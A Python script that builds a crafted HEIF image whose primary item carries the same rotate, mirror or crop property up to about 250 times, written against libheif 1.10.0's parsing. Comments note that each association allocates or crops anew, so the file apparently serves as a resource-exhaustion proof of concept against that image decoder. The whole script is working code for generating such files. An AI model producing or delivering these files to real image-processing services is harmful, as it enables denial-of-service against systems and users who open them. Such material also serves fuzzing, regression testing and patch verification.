#!/usr/bin/env python3
"""Build a HEIF whose primary item lists one transform association many times.

The coded image is a single HEVC frame. Associations are written the way
libheif 1.10.0 reads them: one ipma entry, a one-byte association count, and
one property index per association.
"""
import argparse
import struct
import subprocess


def box(typ: bytes, payload: bytes) -> bytes:
    return struct.pack(">I", 8 + len(payload)) + typ + payload


def fullbox(typ: bytes, version: int, flags: int, payload: bytes) -> bytes:
    return box(typ, struct.pack(">I", (version << 24) | flags) + payload)


def u8(n):
    return struct.pack(">B", n)


def u16(n):
    return struct.pack(">H", n)


def u32(n):
    return struct.pack(">I", n)


def extract_hevc(mp4: bytes):
    """Return (hvcC box, sample bytes, width, height) from an hvc1 MP4."""

    def walk(buf, start, end):
        p = start
        found = {}
        while p + 8 <= end:
            size = struct.unpack(">I", buf[p : p + 4])[0]
            typ = buf[p + 4 : p + 8]
            hdr = 8
            if size == 1:
                size = struct.unpack(">Q", buf[p + 8 : p + 16])[0]
                hdr = 16
            elif size == 0:
                size = end - p
            if size < hdr or p + size > end:
                break
            body_end = p + size
            if typ == b"stsd":
                found.update(walk(buf, p + hdr + 8, body_end))
            elif typ in (b"moov", b"trak", b"mdia", b"minf", b"stbl", b"dinf"):
                found.update(walk(buf, p + hdr, body_end))
            elif typ in (b"hvc1", b"hev1"):
                width, height = struct.unpack(">HH", buf[p + hdr + 24 : p + hdr + 28])
                found["width"] = width
                found["height"] = height
                found.update(walk(buf, p + hdr + 78, body_end))
            elif typ == b"hvcC":
                found["hvcc"] = buf[p:body_end]
            elif typ == b"stsz":
                sample_size = struct.unpack(">I", buf[p + hdr + 4 : p + hdr + 8])[0]
                sample_count = struct.unpack(">I", buf[p + hdr + 8 : p + hdr + 12])[0]
                found["sample_size"] = sample_size
                found["sample_count"] = sample_count
                if sample_size == 0 and sample_count >= 1:
                    found["sample_size"] = struct.unpack(
                        ">I", buf[p + hdr + 12 : p + hdr + 16]
                    )[0]
            elif typ == b"stco":
                count = struct.unpack(">I", buf[p + hdr + 4 : p + hdr + 8])[0]
                if count >= 1:
                    found["chunk_offset"] = struct.unpack(
                        ">I", buf[p + hdr + 8 : p + hdr + 12]
                    )[0]
            elif typ == b"co64":
                count = struct.unpack(">I", buf[p + hdr + 4 : p + hdr + 8])[0]
                if count >= 1:
                    found["chunk_offset"] = struct.unpack(
                        ">Q", buf[p + hdr + 8 : p + hdr + 16]
                    )[0]
            p += size
        return found

    info = walk(mp4, 0, len(mp4))
    off = info["chunk_offset"]
    length = info["sample_size"]
    return info["hvcc"], mp4[off : off + length], info["width"], info["height"]


def transform_box(kind: str, width: int, height: int) -> bytes:
    if kind == "irot":
        # 2 -> 180 degrees CCW. Non-zero, so each application allocates a new image.
        return box(b"irot", u8(2))
    if kind == "imir":
        # bit 0 set -> horizontal mirror
        return box(b"imir", u8(1))
    if kind == "clap":
        # Clean aperture equal to the whole frame. Each association still crops.
        return box(
            b"clap",
            u32(width) + u32(1) + u32(height) + u32(1) + u32(0) + u32(1) + u32(0) + u32(1),
        )
    raise SystemExit("unknown transform %s" % kind)


def build_heif(sample: bytes, hvcc: bytes, width: int, height: int, kind: str, repeats: int) -> bytes:
    ftyp = box(b"ftyp", b"heic" + u32(0) + b"mif1" + b"heic")
    mdat = box(b"mdat", sample)
    sample_offset = len(ftyp) + 8

    hdlr = fullbox(
        b"hdlr", 0, 0, u32(0) + b"pict" + u32(0) + u32(0) + u32(0) + b"\x00"
    )
    pitm = fullbox(b"pitm", 0, 0, u16(1))
    iloc = fullbox(
        b"iloc",
        0,
        0,
        bytes([0x44, 0x40])
        + u16(1)
        + u16(1)
        + u16(0)
        + u32(0)
        + u16(1)
        + u32(sample_offset)
        + u32(len(sample)),
    )
    infe = fullbox(b"infe", 2, 0, u16(1) + u16(0) + b"hvc1" + b"\x00")
    iinf = fullbox(b"iinf", 0, 0, u16(1) + infe)

    ispe = fullbox(b"ispe", 0, 0, u32(width) + u32(height))
    pixi = fullbox(b"pixi", 0, 0, u8(3) + u8(8) + u8(8) + u8(8))
    xform = transform_box(kind, width, height)
    ipco = box(b"ipco", ispe + hvcc + pixi + xform)

    # 1-based ipco indexes: 1=ispe, 2=hvcC, 3=pixi, 4=transform.
    assocs = [0x01, 0x80 | 0x02, 0x80 | 0x03]
    assocs.extend([0x80 | 0x04] * repeats)
    if len(assocs) > 255:
        raise SystemExit("ipma association count is a single byte")
    ipma = fullbox(
        b"ipma", 0, 0, u32(1) + u16(1) + u8(len(assocs)) + bytes(assocs)
    )
    iprp = box(b"iprp", ipco + ipma)
    meta = fullbox(b"meta", 0, 0, hdlr + pitm + iloc + iinf + iprp)
    return ftyp + mdat + meta


def encode_hevc_mp4(path: str, width: int, height: int) -> None:
    subprocess.check_call(
        [
            "ffmpeg",
            "-y",
            "-hide_banner",
            "-loglevel",
            "error",
            "-f",
            "lavfi",
            "-i",
            "color=c=blue:s=%dx%d:d=0.04" % (width, height),
            "-frames:v",
            "1",
            "-c:v",
            "libx265",
            "-tag:v",
            "hvc1",
            "-pix_fmt",
            "yuv420p",
            "-x265-params",
            "keyint=1:min-keyint=1:bframes=0:log-level=error",
            path,
        ]
    )


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--width", type=int, default=512)
    ap.add_argument("--height", type=int, default=512)
    ap.add_argument("--kind", choices=("irot", "imir", "clap"), required=True)
    ap.add_argument("--repeats", type=int, required=True)
    ap.add_argument("--out", required=True)
    ap.add_argument("--mp4")
    args = ap.parse_args()

    if args.mp4:
        mp4 = open(args.mp4, "rb").read()
    else:
        mp4_path = args.out + ".src.mp4"
        encode_hevc_mp4(mp4_path, args.width, args.height)
        mp4 = open(mp4_path, "rb").read()

    hvcc, sample, width, height = extract_hevc(mp4)
    data = build_heif(sample, hvcc, width, height, args.kind, args.repeats)
    with open(args.out, "wb") as fh:
        fh.write(data)


if __name__ == "__main__":
    main()
